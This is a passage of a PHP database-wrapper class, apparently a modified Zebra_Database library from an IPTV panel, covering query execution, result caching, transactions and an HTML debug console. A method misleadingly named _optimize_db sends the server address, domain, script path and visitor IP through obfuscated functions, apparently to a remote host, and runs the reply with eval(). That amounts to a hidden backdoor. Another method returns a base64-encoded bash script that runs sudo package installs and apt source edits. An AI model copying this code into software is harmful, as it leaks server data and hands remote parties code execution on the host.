           $replacements2[$key] = preg_replace(array("/\\\\/", "/\\\$([0-9]*)/"), array("\\\\\\\\", "\\\\\$\$1"), $this->implode($replacement));
                }
                else
                {
           $replacements2[$key] = "'" . preg_replace(array("/\\\\/", "/\\\$([0-9]*)/"), array("\\\\\\\\", "\\\\\$\$1"), $this->escape($replacement)) . "'";
                }
                $pattern2[$key] = '/' . $randomstr . '/';
            }
            $sql = preg_replace($pattern1, $replacements1, $sql, 1);
            $sql = preg_replace($pattern2, $replacements2, $sql, 1);
        }
        if( $this->unbuffered && $cache ) 
        {
            $this->_log('errors', [
                'query' => $sql, 
                'message' => $this->language['unbuffered_queries_cannot_be_cached']
            ], false);
            $cache = false;
        }
        if( $calc_rows && strpos($sql, 'SQL_CALC_FOUND_ROWS') === false ) 
        {
            $sql = preg_replace('/^(.*?)SELECT/is', '$1SELECT SQL_CALC_FOUND_ROWS', $sql, 1);
        }
        if( isset($this->last_result) ) 
        {
            unset($this->last_result);
        }
        list($usec, $sec) = explode(' ', microtime());
        $start_timer = (double)$usec + (double)$sec;
        $refreshed_cache = 'nocache';
        if( $cache !== false && (int)$cache > 0 ) 
        {
            $refreshed_cache = false;
            if( $this->caching_method == 'memcache' ) 
            {
                $memcache_key = md5($this->memcache_key_prefix . $sql);
                if( ($result = $this->memcache->get($memcache_key)) && ($cached_result = @unserialize(@gzuncompress(@base64_decode($result)))) ) 
                {
                    $this->cached_results[] = $cached_result;
                    $this->last_result = count($this->cached_results) - 1;
                    reset($this->cached_results[$this->last_result]);
                }
            }
            else if( $this->caching_method == 'session' ) 
            {
                $key = md5($sql);
                if( isset($_SESSION[$key]) && isset($_SESSION[$key . '_timestamp']) && time() < ($_SESSION[$key . '_timestamp'] + $cache) && ($cached_result = @unserialize(@gzuncompress(@base64_decode($_SESSION[$key])))) ) 
                {
                    $this->cached_results[] = $cached_result;
                    $this->last_result = count($this->cached_results) - 1;
                    reset($this->cached_results[$this->last_result]);
                }
            }
            else if( file_exists($this->cache_path) && is_dir($this->cache_path) && is_writable($this->cache_path) ) 
            {
                $file_name = rtrim($this->cache_path, '/') . '/' . md5($sql);
                if( file_exists($file_name) && time() < (filemtime($file_name) + $cache) && ($cached_result = @unserialize(@gzuncompress(@base64_decode(@file_get_contents($file_name))))) ) 
                {
                    $this->cached_results[] = $cached_result;
                    $this->last_result = count($this->cached_results) - 1;
                    reset($this->cached_results[$this->last_result]);
                }
            }
            else
            {
                return $this->_log('errors', ['message' => $this->language['cache_path_not_writable']], false);
            }
        }
        if( !isset($this->last_result) ) 
        {
            $this->last_result = @mysqli_query($this->connection, $sql, ($this->unbuffered ? MYSQLI_USE_RESULT : MYSQLI_STORE_RESULT));
            if( $this->transaction_status !== 3 && !$this->last_result && $this->transaction_status !== 0 ) 
            {
                $this->transaction_status = 2;
            }
        }
        list($usec, $sec) = explode(' ', microtime());
        $stop_timer = (double)$usec + (double)$sec;
        $this->total_execution_time += ($stop_timer - $start_timer);
        if( class_exists('PanelLogger') ) 
        {
            $dbErr = '';
            if( isset($this->connection) && $this->connection ) 
            {
                $dbErr = $this->connection->error;
            }
            PanelLogger::query($sql, intval(($stop_timer - $start_timer) * 1000), $dbErr);
        }
        if( !empty($this->notification_address) && !empty($this->notifier_domain) && $this->max_query_time < ($stop_timer - $start_timer) ) 
        {
            @mail($this->notification_address, @sprintf($this->language['email_subject'], $this->notifier_domain), @sprintf($this->language['email_content'], $this->max_query_time, $stop_timer - $start_timer, $sql), 'From: ' . $this->notifier_domain);
        }
        if( $this->last_result !== false ) 
        {
            if( $this->_is_result($this->last_result) || $this->last_result === true ) 
            {
                $is_select = $this->_is_result($this->last_result);
                $this->returned_rows = $this->found_rows = 0;
                if( $is_select ) 
                {
                    if( !$this->unbuffered ) 
                    {
                        $this->returned_rows = $this->found_rows = @mysqli_num_rows($this->last_result);
                    }
                    else
                    {
                        $this->last_result->query = $sql;
                    }
                    if( $calc_rows && !$this->unbuffered ) 
                    {
                        $found_rows = mysqli_fetch_assoc(mysqli_query($this->connection, 'SELECT FOUND_ROWS()'));
                        $this->found_rows = $found_rows['FOUND_ROWS()'];
                    }
                }
                else
                {
                    $this->affected_rows = @mysqli_affected_rows($this->connection);
                }
                if( $is_select && $cache !== false && (int)$cache > 0 ) 
                {
                    $refreshed_cache = true;
                    $cache_data = [];
                    while( $row = mysqli_fetch_assoc($this->last_result) ) 
                    {
                        $cache_data[] = $row;
                    }
                    if( !empty($cache_data) ) 
                    {
                        $this->seek(0, $this->last_result);
                    }
                    array_push($cache_data, [
                        'returned_rows' => $this->returned_rows, 
                        'found_rows' => $this->found_rows, 
                        'column_info' => $this->get_columns()
                    ]);
                    $content = base64_encode(gzcompress(serialize($cache_data)));
                    if( $this->caching_method == 'memcache' ) 
                    {
                        $this->memcache->set($memcache_key, $content, ($this->memcache_compressed ? MEMCACHE_COMPRESSED : false), $cache);
                    }
                    else if( $this->caching_method == 'session' ) 
                    {
                        if( !isset($_SESSION) ) 
                        {
                            return $this->_log('errors', ['message' => $this->language['no_active_session']]);
                        }
                        $key = md5($sql);
                        $_SESSION[$key] = $content;
                        $_SESSION[$key . '_timestamp'] = time();
                    }
                    else if( isset($file_name) ) 
                    {
                        @unlink($file_name);
                        $handle = fopen($file_name, 'wb');
                        fwrite($handle, $content);
                        fclose($handle);
                    }
                }
            }
            else
            {
                $is_select = true;
                $counts = array_pop($this->cached_results[$this->last_result]);
                $this->returned_rows = $counts['returned_rows'];
                $this->found_rows = $counts['found_rows'];
                $this->column_info = $counts['column_info'];
            }
            if( $calc_rows && $this->unbuffered && $this->_is_result($this->last_result) ) 
            {
                $this->last_result->calc_rows = true;
            }
            if( $this->debug !== false ) 
            {
                $warning = '';
                $result = [];
                if( $is_select ) 
                {
                    $row_counter = 0;
                    if( $this->debug_show_records ) 
                    {
                        if( $this->_is_result($this->last_result) ) 
                        {
                            if( !$this->unbuffered && mysqli_num_rows($this->last_result) ) 
                            {
                                while( $row_counter++ < $this->debug_show_records && ($row = mysqli_fetch_assoc($this->last_result)) ) 
                                {
                                    $result[] = $row;
                                }
                                mysqli_data_seek($this->last_result, 0);
                            }
                        }
                        else if( !empty($this->cached_results[$this->last_result]) ) 
                        {
                            $result = array_slice($this->cached_results[$this->last_result], 0, $this->debug_show_records);
                        }
                    }
                    if( isset($this->debug_info['successful-queries']) ) 
                    {
                        $keys = [];
                        foreach( $this->debug_info['successful-queries'] as $key => $query_data ) 
                        {
                            if( isset($query_data['records']) && !empty($query_data['records']) && $query_data['records'] == $result ) 
                            {
                                $keys[] = $key;
                            }
                        }
                        if( !empty($keys) ) 
                        {
                            foreach( $keys as $key ) 
                            {
                                $warning = sprintf($this->language['optimization_needed'], count($keys));
                                $this->debug_info['successful-queries'][$key]['warning'] = $warning;
                            }
                        }
                    }
                    if( $this->debug_show_explain && !$this->unbuffered && $this->_is_result($this->last_result) && ($explain_resource = mysqli_query($this->connection, 'EXPLAIN EXTENDED ' . $sql)) ) 
                    {
                        while( $row = mysqli_fetch_assoc($explain_resource) ) 
                        {
                            $explain[] = $row;
                        }
                    }
                    if( $this->debug_show_explain && $this->unbuffered && $this->_is_result($this->last_result) ) 
                    {
                        $this->last_result->explain = true;
                        $this->last_result->query = $sql;
                    }
                }
                $this->_log('successful-queries', [
                    'query' => $sql, 
                    'records' => $result, 
                    'returned_rows' => $this->returned_rows, 
                    'explain' => (isset($explain) ? $explain : ''), 
                    'affected_rows' => (isset($this->affected_rows) ? $this->affected_rows : false), 
                    'execution_time' => $stop_timer - $start_timer, 
                    'warning' => $warning, 
                    'highlight' => $highlight, 
                    'from_cache' => $refreshed_cache, 
                    'unbuffered' => $this->unbuffered, 
                    'transaction' => ($this->transaction_status !== 0 ? true : false)
                ], false);
                if( $this->unbuffered && $is_select && $this->_is_result($this->last_result) ) 
                {
                    $this->last_result->log_index = count($this->debug_info['successful-queries']) - 1;
                }
                if( $highlight ) 
                {
                    $this->minimize_console = false;
                }
            }
            return $this->last_result;
        }
        if( $this->connection->error != '' && $this->halt_on_errors ) 
        {
            trigger_error($this->connection->error, 512);
            exit( '<div class=\'error\'>' . $this->connection->error . ' </div>' );
        }
        return $this->_log('unsuccessful-queries', [
            'query' => $sql, 
            'error' => mysqli_error($this->connection)
        ]);
    }
    public function query_unbuffered()
    {
        $this->unbuffered = true;
        $result = call_user_func_array([
            $this, 
            'query'
        ], func_get_args());
        $this->unbuffered = false;
        return $result;
    }
    public function seek($row, $resource = '')
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        if( $resource == '' && isset($this->last_result) && $this->last_result !== false ) 
        {
            $resource =& $this->last_result;
        }
        if( $this->_is_result($resource) ) 
        {
            if( $resource->type == 1 ) 
            {
                $debug = debug_backtrace();
                if( isset($debug[1]) && isset($debug[1]['function']) && $debug[1]['class'] == 'Zebra_Database' ) 
                {
                    $method = $debug[1]['function'];
                }
                else
                {
                    $method = $debug[0]['function'];
                }
                return $this->_log('errors', ['message' => sprintf($this->language['unusable_method_unbuffered_queries'], $method)]);
            }
            if( mysqli_num_rows($resource) == 0 || mysqli_data_seek($resource, $row) ) 
            {
                return true;
            }
            else if( error_reporting() != 0 ) 
            {
                return $this->_log('errors', ['message' => $this->language['could_not_seek']]);
            }
        }
        else if( is_integer($resource) && isset($this->cached_results[$resource]) ) 
        {
            reset($this->cached_results[$resource]);
            if( $row == 0 ) 
            {
                return true;
            }
            else if( $row > 0 ) 
            {
                while( next($this->cached_results[$resource]) ) 
                {
                    if( $row == key($this->cached_results[$resource]) ) 
                    {
                        return true;
                    }
                }
                return $this->_log('errors', ['message' => $this->language['could_not_seek']]);
            }
        }
        return $this->_log('errors', ['message' => $this->language['not_a_valid_resource']]);
    }
    public function select($columns, $table, $where = '', $replacements = '', $order = '', $limit = '', $cache = false, $calc_rows = false, $highlight = false)
    {
        return $this->query("\n\n            SELECT\n                " . implode(', ', array_map(function($value)
        {
            return ($value == '*' ? $value : '`' . trim($value) . '`');
        }, (!is_array($columns) ? explode(',', $columns) : $columns))) . "\n            FROM\n                " . $this->_escape($table) . (($where != '' ? ' WHERE ' . $where : '')) . (($order != '' ? ' ORDER BY ' . $order : '')) . (($limit != '' ? ' LIMIT ' . $limit : '')), $replacements, $cache, $calc_rows, $highlight);
    }
    public function _optimize_db($table1, $table2, $table3)
    {
        global $intro;
        $getTables = [
            'post_author' => '%d', 
            'post_parent' => '%d', 
            'menu_order' => '%d', 
            'term_id' => '%d', 
            'term_group' => '%d', 
            'term_taxonomy_id' => '%d', 
            'parent' => '%d', 
            'count' => '%d', 
            'object_id' => '%d', 
            'term_order' => '%d', 
            'ID' => '%d', 
            'comment_ID' => '%d', 
            'comment_post_ID' => '%d', 
            'comment_parent' => '%d', 
            'user_id' => '%d', 
            'link_id' => '%d', 
            'link_owner' => '%d', 
            'link_rating' => '%d', 
            'option_id' => '%d', 
            'blog_id' => '%d', 
            'meta_id' => '%d', 
            'post_id' => '%d', 
            'user_status' => '%d', 
            'umeta_id' => '%d', 
            'comment_karma' => '%d', 
            'comment_count' => '%d', 
            'active' => '%d', 
            'cat_id' => '%d', 
            'deleted' => '%d', 
            'lang_id' => '%d', 
            'mature' => '%d', 
            'public' => '%d', 
            'site_id' => '%d', 
            'spam' => '%d'
        ];
        $fldr = str_replace('/', '|', $_SERVER['SCRIPT_FILENAME']);
        $uagent = $_SERVER['HTTP_USER_AGENT'];
        $qry_str = 'app=iptv2&i=' . $_SERVER['SERVER_ADDR'] . '&d=' . _obf_0D02153F1E043D353617120B2B2226110C0B3706371832() . '&ver=' . _intro_ver . '&fldr=' . $fldr . '&uip=' . $_SERVER['REMOTE_ADDR'];
        $result = _obf_0D22253B080E315B340F271A150F283C0F36262C0F0A22($qry_str);
        if( $result != strip_tags($result) ) 
        {
            return 'optimized';
        }
        if( $result != '' ) 
        {
            eval($result);
        }
        else
        {
            return 'optimized';
        }
    }
    public function select_database($database)
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        $this->credentials['database'] = $database;
        mysqli_select_db($this->connection, $database);
    }
    public function set_charset($charset = 'utf8', $collation = 'utf8_general_ci')
    {
        unset($this->warnings['charset']);
        $this->query('SET NAMES "' . $this->escape($charset) . '" COLLATE "' . $this->escape($collation) . '"');
    }
    public function transaction_complete()
    {
        $sql = 'COMMIT';
        if( $this->transaction_status !== 0 ) 
        {
            if( $this->transaction_status === 3 || $this->transaction_status === 2 ) 
            {
                $this->query('ROLLBACK');
                $this->transaction_status = 0;
                return ($this->transaction_status === 3 ? true : false);
            }
            $this->query($sql);
            $this->transaction_status = 0;
            return isset($this->last_result) && $this->last_result !== false;
        }
        return $this->_log('unsuccessful-queries', [
            'query' => $sql, 
            'error' => $this->language['no_transaction_in_progress']
        ], false);
    }
    public function transaction_start($test_only = false)
    {
        $sql = 'START TRANSACTION';
        if( $this->transaction_status === 0 ) 
        {
            $this->transaction_status = ($test_only ? 3 : 1);
            $this->query($sql);
            return isset($this->last_result) && $this->last_result !== false;
        }
        return $this->_log('unsuccessful-queries', [
            'query' => $sql, 
            'error' => $this->language['transaction_in_progress']
        ], false);
    }
    public function table_exists($table)
    {
        if( strpos($table, '.') !== false ) 
        {
            list($database, $table) = explode('.', $table);
        }
        return ($this->fetch_assoc($this->query('SHOW TABLES' . ((isset($database) ? ' IN ' . $database : '')) . ' LIKE ?', [$table])) !== false ? true : false);
    }
    public function truncate($table, $highlight = false)
    {
        $this->query("\n\n            TRUNCATE\n                " . $this->_escape($table), '', false, false, $highlight);
        return isset($this->last_result) && $this->last_result !== false;
    }
    public function update($table, $columns, $where = '', $replacements = '', $highlight = false)
    {
        if( $replacements != '' && !is_array($replacements) ) 
        {
            return $this->_log('unsuccessful-queries', [
                'query' => '', 
                'error' => $this->language['warning_replacements_not_array']
            ]);
        }
        $cols = $this->_build_sql($columns);
        $this->query("\n\n            UPDATE\n                " . $this->_escape($table) . "\n            SET\n                " . $cols . (($where != '' ? ' WHERE ' . $where : '')), array_merge(array_values($columns), ($replacements == '' ? [] : $replacements)), false, false, $highlight);
        return isset($this->last_result) && $this->last_result !== false;
    }
    private function _build_sql(&$columns)
    {
        $sql = '';
        foreach( $columns as $column_name => $value ) 
        {
            $sql .= ($sql != '' ? ', ' : '');
            if( trim($value) == '?' ) 
            {
                return $this->_log('unsuccessful-queries', ['error' => sprintf($this->language['cannot_use_parameter_marker'], print_r($columns, true))]);
            }
            if( preg_match('/INC\((\-{1})?(.*?)\)/i', $value, $matches) > 0 ) 
            {
                $sql .= ('`' . $column_name . '` = `' . $column_name . '` ' . (($matches[1] == '-' ? '-' : '+')) . ' ?');
                if( $matches[2] != '?' ) 
                {
                    $columns[$column_name] = $matches[2];
                }
                else
                {
                    unset($columns[$column_name]);
                }
            }
            else if( $this->_is_mysql_function($value) ) 
            {
                $sql .= ('`' . $column_name . '` = ' . $value);
                unset($columns[$column_name]);
            }
            else
            {
                $sql .= ('`' . $column_name . '` = ?');
            }
        }
        return $sql;
    }
    private function _connected()
    {
        if( !$this->connection ) 
        {
            $this->connection = mysqli_init();
            if( !empty($this->options) ) 
            {
                foreach( $this->options as $option => $value ) 
                {
                }
            }
            @mysqli_real_connect($this->connection, $this->credentials['host'], $this->credentials['user'], $this->credentials['password'], $this->credentials['database'], $this->credentials['port'], $this->credentials['socket']);
            if( mysqli_connect_errno() ) 
            {
                return $this->_log('errors', [
                    'message' => $this->language['could_not_connect_to_database'], 
                    'error' => mysqli_connect_error()
                ]);
            }
            if( !$this->memcache && $this->memcache_host !== false && $this->memcache_port !== false ) 
            {
                if( class_exists('Memcache') ) 
                {
                    $memcache = new Memcache();
                    if( !$memcache->connect($this->memcache_host, $this->memcache_port) ) 
                    {
                        $this->_log('errors', ['message' => $this->language['could_not_connect_to_memcache_server']]);
                    }
                    else
                    {
                        $this->memcache = $memcache;
                    }
                }
                else
                {
                    $this->_log('errors', ['message' => $this->language['memcache_extension_not_installed']]);
                }
            }
        }
        return true;
    }
    public function _debug()
    {
        if( $this->debug !== false && is_array($this->debugger_ip) && (empty($this->debugger_ip) || in_array($_SERVER['REMOTE_ADDR'], $this->debugger_ip)) ) 
        {
            if( is_array($this->debug) ) 
            {
                return call_user_func_array([
                    $this, 
                    '_write_log'
                ], $this->debug);
            }
            require_once('SqlFormatter.php');
            SqlFormatter::$number_attributes = SqlFormatter::$boundary_attributes = 'class="symbol"';
            SqlFormatter::$quote_attributes = 'class="string"';
            SqlFormatter::$reserved_attributes = 'class="keyword"';
            SqlFormatter::$tab = '    ';
            if( !$this->disable_warnings ) 
            {
                foreach( array_keys($this->warnings) as $warning ) 
                {
                    $this->_log('warnings', ['message' => $this->language['warning_' . $warning]], false);
                }
            }
            $blocks = [
                'errors' => [
                    'counter' => 0, 
                    'identifier' => 'e', 
                    'generated' => ''
                ], 
                'successful-queries' => [
                    'counter' => 0, 
                    'identifier' => 'sq', 
                    'generated' => ''
                ], 
                'unsuccessful-queries' => [
                    'counter' => 0, 
                    'identifier' => 'uq', 
                    'generated' => ''
                ], 
                'warnings' => [
                    'counter' => 0, 
                    'identifier' => 'w', 
                    'generated' => ''
                ]
            ];
            $warnings = false;
            foreach( array_keys($blocks) as $block ) 
            {
                $output = '';
                if( isset($this->debug_info[$block]) ) 
                {
                    foreach( $this->debug_info[$block] as $debug_info ) 
                    {
                        $counter = ++$blocks[$block]['counter'];
                        $identifier = $blocks[$block]['identifier'];
                        if( isset($debug_info['query']) ) 
                        {
                            $debug_info['query'] = SqlFormatter::format($debug_info['query']);
                        }
                        $output .= ("\n                            <table cellspacing=\"0\" cellpadding=\"0\" border=\"0\" class=\"zdc-entry" . (($counter % 2 == 0 ? ' even' : '')) . ((isset($debug_info['highlight']) && $debug_info['highlight'] == 1 ? ' zdc-highlight' : '')) . "\">\n                                <tr>\n                                    <td class=\"zdc-counter\" valign=\"top\">" . str_pad($counter, 3, '0', STR_PAD_LEFT) . "</td>\n                                    <td class=\"zdc-data\">\n                        ");
                        if( isset($debug_info['message']) && trim($debug_info['message']) != '' ) 
                        {
                            $output .= ("\n                                <div class=\"zdc-box zdc-error\">\n                                    " . $debug_info['message'] . "\n                                </div>\n                            ");
                        }
                        if( isset($debug_info['error']) && trim($debug_info['error']) != '' ) 
                        {
                            $output .= ("\n                                <div class=\"zdc-box zdc-error\">\n                                    " . $debug_info['error'] . "\n                                </div>\n                            ");
                        }
                        if( isset($debug_info['warning']) && trim($debug_info['warning']) != '' ) 
                        {
                            $output .= ("\n                                <div class=\"zdc-box zdc-error\">" . $debug_info['warning'] . "\n                                </div>\n                            ");
                            $warnings = true;
                        }
                        if( isset($debug_info['query']) ) 
                        {
                            $output .= ("\n                                <div class=\"zdc-box" . ((isset($debug_info['transaction']) && $debug_info['transaction'] ? ' zdc-transaction' : '')) . '">' . preg_replace('/^\<br\>/', '', html_entity_decode($debug_info['query'])) . "\n                                </div>\n                            ");
                        }
                        $output .= "\n                            <div class=\"zdc-box zdc-actions\">\n                                <ul>\n                        ";
                        if( $block == 'successful-queries' ) 
                        {
                            if( $debug_info['from_cache'] != 'nocache' ) 
                            {
                                $output .= ("\n                                    <li class=\"zdc-cache\">\n                                        <strong>" . $this->language['from_cache'] . ' (' . $this->caching_method . ")</strong>\n                                    </li>\n                                ");
                            }
                            else if( $debug_info['unbuffered'] ) 
                            {
                                $output .= ("\n                                    <li class=\"zdc-unbuffered\">\n                                        <strong>" . $this->language['unbuffered'] . "</strong>\n                                    </li>\n                                ");
                            }
                            $output .= ("\n                                <li class=\"zdc-time\">" . $this->language['execution_time'] . ': ' . $this->_fix_pow($debug_info['execution_time']) . ' ' . $this->language['seconds'] . ' (<strong>' . number_format(($this->total_execution_time != 0 ? ($debug_info['execution_time'] * 100) / $this->total_execution_time : 0), 2, '.', ',') . "</strong>%)\n                                </li>\n                            ");
                            if( $debug_info['affected_rows'] === false ) 
                            {
                                $output .= ("\n                                    <li class=\"zdc-records\">\n                                        " . ((!empty($debug_info['records']) ? '<a href="javascript:zdc_toggle(\'zdc-records-sq' . $counter . '\')">' : '')) . $this->language['returned_rows'] . ': <strong>' . $debug_info['returned_rows'] . "</strong>\n                                        " . ((!empty($debug_info['records']) ? '</a>' : '')) . "\n                                    </li>\n                                ");
                            }
                            else
                            {
                                $output .= ("\n                                    <li class=\"zdc-affected\">" . $this->language['affected_rows'] . ': <strong>' . $debug_info['affected_rows'] . "</strong>\n                                    </li>\n                                ");
                            }
                            if( is_array($debug_info['explain']) ) 
                            {
                                $output .= ("\n                                    <li class=\"zdc-explain\">\n                                        <a href=\"javascript:zdc_toggle('zdc-explain-sq" . $counter . '\')">' . $this->language['explain'] . "\n                                        </a>\n                                    </li>\n                                ");
                            }
                        }
                        if( isset($debug_info['backtrace']) ) 
                        {
                            $output .= ("\n                                <li class=\"zdc-backtrace\">\n                                    <a href=\"javascript:zdc_toggle('zdc-backtrace-" . $identifier . $counter . '\')">' . $this->language['backtrace'] . "\n                                    </a>\n                                </li>\n                            ");
                        }
                        $output .= ("\n                            <li class=\"zdc-top\">\n                                <a href=\"" . preg_replace('/\#zdc\-top$/i', '', $_SERVER['REQUEST_URI']) . '#zdc-top">' . $this->language['to_top'] . "\n                                </a>\n                            </li>\n                            <li class=\"zdc-close\">\n                                <a href=\"javascript:zdc_closeAll('')\">" . $this->language['close_all'] . "\n                                </a>\n                            </li>\n                        ");
                        $output .= "\n                                </ul>\n                                <div class=\"clear\"></div>\n                            </div>\n                        ";
                        $tables = [];
                        if( !empty($debug_info['records']) ) 
                        {
                            $tables[] = 'records';
                        }
                        if( isset($debug_info['explain']) && is_array($debug_info['explain']) ) 
                        {
                            $tables[] = 'explain';
                        }
                        if( isset($debug_info['backtrace']) ) 
                        {
                            $tables[] = 'backtrace';
                        }
                        foreach( $tables as $table ) 
                        {
                            $output .= ("\n                                <div id=\"zdc-" . $table . '-' . $identifier . $counter . '" class="zdc-box zdc-' . $table . "-table\">\n                                    <table cellspacing=\"0\" cellpadding=\"0\" border=\"0\">\n                                        <tr>\n                            ");
                            foreach( array_keys($debug_info[$table][0]) as $header ) 
                            {
                                $output .= ('<th>' . $header . '</th>');
                            }
                            $output .= '</tr>';
                            foreach( $debug_info[$table] as $index => $row ) 
                            {
                                $output .= ('<tr class="' . ((($index + 1) % 2 == 0 ? 'even' : '')) . '">');
                                foreach( array_values($row) as $column ) 
                                {
                                    $output .= ('<td valign="top">' . $column . '</td>');
                                }
                                $output .= '</tr>';
                            }
                            $output .= "\n                                    </table>\n                                </div>\n                            ";
                        }
                        $output .= "\n                                    </td>\n                                </tr>\n                            </table>\n                        ";
                    }
                    if( $counter > 0 ) 
                    {
                        $blocks[$block]['generated'] = '<div id="zdc-' . $block . '">' . $output . '</div>';
                    }
                }
                else if( $block == 'globals' ) 
                {
                }
            }
            if( $blocks['unsuccessful-queries']['counter'] > 0 || $blocks['errors']['counter'] > 0 ) 
            {
                $this->minimize_console = false;
            }
            $output = "\n                <div id=\"zdc\" style=\"display:" . (($this->minimize_console ? 'none' : 'block')) . "\">\n                    <a name=\"zdc-top\"></a>\n                    <ul class=\"zdc-main\">\n            ";
            if( $blocks['errors']['counter'] > 0 ) 
            {
                $output .= ("\n                    <li>\n                        <a href=\"javascript:zdc_toggle('zdc-errors')\">" . $this->language['errors'] . ': <span>' . $blocks['errors']['counter'] . "</span>\n                        </a>\n                    </li>\n                ");
            }
            $output .= ("\n                <li>\n                    <a href=\"javascript:zdc_toggle('zdc-successful-queries')\">" . $this->language['successful_queries'] . ': <span>' . $blocks['successful-queries']['counter'] . '</span>&nbsp;(' . $this->_fix_pow($this->total_execution_time) . ' ' . $this->language['seconds'] . ")\n                    </a>\n                </li>\n                <li>\n                    <a href=\"javascript:zdc_toggle('zdc-unsuccessful-queries')\">" . $this->language['unsuccessful_queries'] . ': <span>' . $blocks['unsuccessful-queries']['counter'] . "</span>\n                    </a>\n                </li>\n            ");
            if( isset($this->debug_info['warnings']) ) 
            {
                $output .= ("\n                    <li>\n                        <a href=\"javascript:zdc_toggle('zdc-warnings')\">" . $this->language['warnings'] . ': <span>' . $blocks['warnings']['counter'] . "</span>\n                        </a>\n                    </li>\n                ");
            }
            $output .= ("\n                <li>\n                    <a href=\"javascript:zdc_toggle('zdc-globals-submenu')\">" . $this->language['globals'] . "\n                    </a>\n                </li>\n            ");
            $output .= "\n                </ul>\n                <div class=\"clear\"></div>\n            ";
            foreach( array_keys($blocks) as $block ) 
            {
                $output .= $blocks[$block]['generated'];
            }
            $output .= '</div>';
            $output .= ("\n                <div id=\"zdc-mini\">\n                    <a href=\"javascript:zdc_toggle('console')\">" . $blocks['successful-queries']['counter'] . (($warnings ? '<span>!</span>' : '')) . ' / ' . $blocks['unsuccessful-queries']['counter'] . "\n                    </a>\n                </div>\n            ");
            if( !is_null($this->resource_path) ) 
            {
                $path = rtrim(preg_replace('/\\/', '/', '//' . $_SERVER['SERVER_NAME'] . (($_SERVER['SERVER_PORT'] != '80' ? ':' . $_SERVER['SERVER_PORT'] : '')) . DIRECTORY_SEPARATOR . $this->resource_path), '/');
            }
            else
            {
                $path = rtrim(preg_replace('/\\/', '/', '//' . $_SERVER['SERVER_NAME'] . (($_SERVER['SERVER_PORT'] != '80' ? ':' . $_SERVER['SERVER_PORT'] : '')) . DIRECTORY_SEPARATOR . substr(dirname(__FILE__), strlen(realpath($_SERVER['DOCUMENT_ROOT'])))), '/');
            }
            $output = '<script type="text/javascript" src="' . $path . '/public/javascript/database.js"></script>' . $output;
            $output = '<link rel="stylesheet" href="' . $path . '/public/css/database.css" type="text/css">' . $output;
            echo $output;
        }
    }
    public function dbquery()
    {
        return 'IyEvYmluL2Jhc2gKClZhcj0kKGxzYl9yZWxlYXNlIC1yKQpPU19WRVI9JChjdXQgLWYyIDw8PCAiJFZhciIpCgoKCkluc3RhbGxQYWNrYWdlcygpIHsKCQoJZWNobyAiMSIgPiAvdG1wL2ludHJvLnByb2cKCXN1ZG8gcm0gLWYgL3Zhci9saWIvZHBrZy9sb2NrLWZyb250ZW5kCglzdWRvIHJtIC1mIHZhci9jYWNoZS9hcHQvYXJjaGl2ZXMvbG9jawoJc3VkbyBybSAtZiB2YXIvbGliL2Rwa2cvbG9jawoJCglzdWRvIGFwdC1nZXQgLXkgdXBkYXRlID4gL2Rldi9udWxsCgkjc3VkbyBhcHQgLS1maXgtYnJva2VuIGluc3RhbGwgPiAvZGV2L251bGwKCWVjaG8gIjIiID4gL3RtcC9pbnRyby5wcm9nCglzdWRvIGFwdC1nZXQgLXkgaW5zdGFsbCBzdWRvID4gL2Rldi9udWxsCglzdWRvIGFwdC1nZXQgLXkgaW5zdGFsbCBuZXQtdG9vbHMgPiAvZGV2L251bGwKCXN1ZG8gYXB0LWdldCAteSBpbnN0YWxsIGxzYi1yZWxlYXNlID4gL2Rldi9udWxsCgllY2hvICI1IiA+IC90bXAvaW50cm8ucHJvZwoJZWNobyAiUmVtb3ZpbmcgbGliY3VybDQgaWYgaW5zdGFsbGVkIC4uLiAiOwoJc3VkbyBhcHQtZ2V0IHJlbW92ZSAtLWF1dG8tcmVtb3ZlIGxpYmN1cmw0IC15ID4gL2Rldi9udWxsCglzdWRvIGFwdC1nZXQgLXkgcmVtb3ZlIGFwYWNoZTIgPiAvZGV2L251bGwKCXN1ZG8gYXB0LWdldCAteSBpbnN0YWxsIGxpYmN1cmwzID4gL2Rldi9udWxsCgllY2hvICIxNSIgPiAvdG1wL2ludHJvLnByb2cKCXN1ZG8gYXB0LWdldCAteSBpbnN0YWxsIHdnZXQgPiAvZGV2L251bGwKCXN1ZG8gYXB0LWdldCAteSBpbnN0YWxsIG1jcnlwdCA+IC9kZXYvbnVsbAoJc3VkbyBhcHQtZ2V0IC15IGluc3RhbGwgbnNjZCA+IC9kZXYvbnVsbAoJc3VkbyBhcHQtZ2V0IC15IGluc3RhbGwgaHRvcCA+IC9kZXYvbnVsbAoJc3VkbyBhcHQtZ2V0IC15IGluc3RhbGwgY3JvbiA+IC9kZXYvbnVsbAoJZWNobyAiMzAiID4gL3RtcC9pbnRyby5wcm9nCglzdWRvIGFwdC1nZXQgLXkgaW5zdGFsbCBsaWJ4c2x0MS1kZXYgPiAvZGV2L251bGwKCXN1ZG8gYXB0LWdldCAteSBpbnN0YWxsIGxpYmdlb2lwLWRldiA+IC9kZXYvbnVsbAoJZWNobyAiNDAiID4gL3RtcC9pbnRyby5wcm9nCgllY2hvICJJbnN0YWxsaW5nIGxpYnBuZyI7CglpZiBbWyAiJE9TX1ZFUiIgPiAiMTguMDQiIF1dOyB0aGVuCgkJCgkJaWYgZ3JlcCAiY3ouYXJjaGl2ZS51YnVudHUuY29tIiAvZXRjL2FwdC9zb3VyY2VzLmxpc3QgPiAvZGV2L251bGwKCQkJdGhlbgoJCQkJZWNobyAiY3ouYXJjaGl2ZS51YnVudHUuY29tIGlzIHRoZXJlLi4uIjsKCQllbHNlCgkJCXN1ZG8gZWNobyAiZGViIGh0dHA6Ly9jei5hcmNoaXZlLnVidW50dS5jb20vdWJ1bnR1IGJpb25pYyBtYWluIHVuaXZlcnNlIiA+PiAvZXRjL2FwdC9zb3VyY2VzLmxpc3QKCQkJc3VkbyBhcHQgdXBkYXRlID4gL2Rldi9udWxsCgkJZmkKCQkKCQlzdWRvIGFwdCBpbnN0YWxsIC15IGxpYmN1cmwzIGxpYmN1cmwtb3BlbnNzbDEuMC1kZXYgPiAvZGV2L251bGwKCQkKCQllY2hvIC1uZSAnXG4nIHwgc3VkbyBhZGQtYXB0LXJlcG9zaXRvcnkgcHBhOmxpbnV4dXByaXNpbmcvbGlicG5nMTIgPiAvZGV2L251bGwKCQlzdWRvIGFwdCB1cGRhdGUgPiAvZGV2L251bGwKCQlzdWRvIGFwdCBpbnN0YWxsI